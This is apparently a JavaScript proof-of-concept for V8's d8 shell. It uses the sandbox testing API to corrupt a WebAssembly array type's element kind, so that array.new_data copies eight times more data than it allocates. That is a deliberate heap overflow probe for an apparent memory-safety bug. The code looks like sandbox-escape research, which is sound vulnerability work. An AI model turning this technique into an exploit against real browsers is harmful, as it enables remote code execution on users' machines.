// Dynamic A/B probe for the WasmArray `array.new_data` authority split.
//
// Static finding: Runtime_WasmArrayNewSegment derives every *check* (MaxLength,
// source range) from WasmTypeInfo::element_type(), while the allocation size
// comes from Map::WasmByte1, and the final MemCopy width comes from
// TypeInfo again. If TypeInfo says i64 but the Map stride says 1 byte, the
// source-range check uses 8x the real payload and MemCopy writes 8x.
//
// This probe flips ONLY the WasmTypeInfo element kind of the i8 array *type*
// used by the module immediate, then executes array.new_data. The array being
// created is a fresh object, so no pre-corrupted array is needed.

if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function' ||
    typeof Sandbox.readObjectField !== 'function' ||
    typeof Sandbox.getObjectAt !== 'function') {
  throw new Error('sandbox testing APIs unavailable');
}

d8.file.execute('pocs/lib/wasm-module-builder.js');

const builder = new WasmModuleBuilder();
const $i8 = builder.addArray(kWasmI8, {mutability: true});
const $i64 = builder.addArray(kWasmI64, {mutability: true});
const refT = wasmRefType($i8);
const ref64 = wasmRefType($i64);

// Passive data segment: 128 bytes, comfortably larger than any i8 payload we
// ask for, so an i64-width check against the *segment* still passes.
const seg = Array.from({length: 128}, (_, i) => (i * 29 + 0x41) & 0xff);
const $data = builder.addPassiveDataSegment(seg);

builder.addFunction('alloc_i8', makeSig([kWasmI32], [refT]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i8])
    .exportFunc();
builder.addFunction('alloc_i64', makeSig([kWasmI32], [ref64]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $i64])
    .exportFunc();

// array.new_data: [offset, length] on the stack, then the immediates.
builder.addFunction('new_i8_data', makeSig([kWasmI32, kWasmI32], [refT]))
    .addBody([
      kExprLocalGet, 0, kExprLocalGet, 1,
      kGCPrefix, kExprArrayNewData, $i8, $data,
    ])
    .exportFunc();
builder.addFunction('len_u8', makeSig([refT], [kWasmI32]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayLen])
    .exportFunc();

const x = builder.instantiate().exports;

print('PROBE start');
// Establish that a normal new_data works before touching metadata.
const controlArray = x.new_i8_data(0, 16);
print('CONTROL_OK new_data(offset=0,len=16) -> len=' + x.len_u8(controlArray));

// Locate the WasmTypeInfo that backs the i8 array type.
const i8Map = Sandbox.getObjectAt(
    Sandbox.readObjectField(x.alloc_i8(1), 0));
const i8Ti = Sandbox.getObjectAt(Sandbox.readObjectField(i8Map, 0x14));
const oldKind = Sandbox.readObjectField(i8Ti, 0x8);

const i64Map = Sandbox.getObjectAt(
    Sandbox.readObjectField(x.alloc_i64(1), 0));
const i64Ti = Sandbox.getObjectAt(Sandbox.readObjectField(i64Map, 0x14));
const i64Kind = Sandbox.readObjectField(i64Ti, 0x8);

const stride = Sandbox.readObjectField(i8Map, 9, 8);   // Map::WasmByte1
print('META stride=' + stride + ' i8Kind=' + oldKind + ' i64Kind=' + i64Kind);
if (stride !== 1 || oldKind === i64Kind) {
  throw new Error('unexpected metadata; refusing to flip');
}

// Flip the i8 array *type's* element kind to i64. The module immediate still
// validates as an i8 array (that is baked into the decoded function body),
// but the runtime will now read element_type() as i64 from this TypeInfo.
Sandbox.corruptObjectField(i8Ti, 0x8, i64Kind, 32);
print('FLIPPED i8 typeinfo -> i64; asking for length=16 (payload would be 16 bytes)');

let returned = 'no';
let err = '';
try {
  // 16 i8 elements = 16 payload bytes of allocation; i64 width would MemCopy 128.
  const arr = x.new_i8_data(0, 16);
  returned = 'len=' + x.len_u8(arr);
} catch (e) {
  err = String(e).slice(0, 160);
}

Sandbox.corruptObjectField(i8Ti, 0x8, oldKind, 32);
print('RESTORED i8Kind=' + Sandbox.readObjectField(i8Ti, 0x8) + ' expected=' + oldKind);
print('RESULT returned=' + returned + ' error=' + err);
print('DONE');